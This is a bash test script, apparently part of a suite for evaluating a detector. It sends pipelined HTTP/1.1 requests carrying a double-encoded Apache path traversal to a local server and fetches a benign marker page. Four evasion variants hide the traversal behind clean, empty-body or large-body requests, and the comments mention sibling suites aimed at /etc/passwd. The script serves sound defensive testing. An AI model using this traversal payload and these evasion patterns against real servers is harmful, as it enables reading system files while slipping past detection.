#!/bin/bash
# FALSE-POSITIVE suite: apply the same technique as the leak suites — HTTP/1.1
# request pipelining on one keep-alive connection with the traversal request
# embedded — but serve a benign TEST PAGE instead of /etc/passwd. The test page
# (fptest.html, placed in the Apache webroot) carries the marker "FPTEST" and no
# "root:x:" line. A technique-based detector that flags the pipelining pattern
# would raise a FALSE POSITIVE on benign content: expected no leak, actual leak
# of the benign page.
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# benign test page is served (expected leak=no).
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" no
}

# Override check(): "leak" = the benign test page was served (marker FPTEST
# present AND no root:x:). All cases assert expected leak=no, so the confusion
# matrix classifies them as false_positive. Also appends one analysis row to
# the category results.csv.
check() {
    local name="$1"; local log="$2"
    local leak=no
    if grep -q "FPTEST" "$log" && ! grep -q "root:x:" "$log"; then
        leak=yes
    fi
    local res=FAIL reason
    if [ "$leak" = "yes" ]; then
        res=PASS
        echo "PASS: $name (leak=yes expected leak=no)"
        PASS=$((PASS+1))
        reason="false positive: benign test page served (marker FPTEST present, no /etc/passwd)"
    else
        echo "FAIL: $name (expected leak=no, got $leak)"
        FAIL=$((FAIL+1))
        reason="no false positive: benign test page not served (FPTEST marker absent)"
    fi
    csv_row "$name" "$log" no "$leak" "$res" "$reason"
}

evasion "1. Pipelined clean GET then traversal to the test page"
fp_clean_then_testpage() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_pipelined_clean_then_testpage fp_clean_then_testpage

evasion "2. POST with zero body keeps the pipeline open, test page served"
fp_post0_then_testpage() {
    printf 'POST / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp2_post_cl0_then_testpage fp_post0_then_testpage

evasion "3. Large clean body then traversal to the test page"
fp_large_then_testpage() {
    printf 'POST / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 2000\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    head -c 2000 < /dev/zero | tr '\0' 'A'
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp3_large_body_then_testpage fp_large_then_testpage

evasion "4. Three-request pipeline, test-page traversal in the middle"
fp_mid_testpage() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT"
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$PORT"
}
fp_case fp4_testpage_in_middle fp_mid_testpage

finish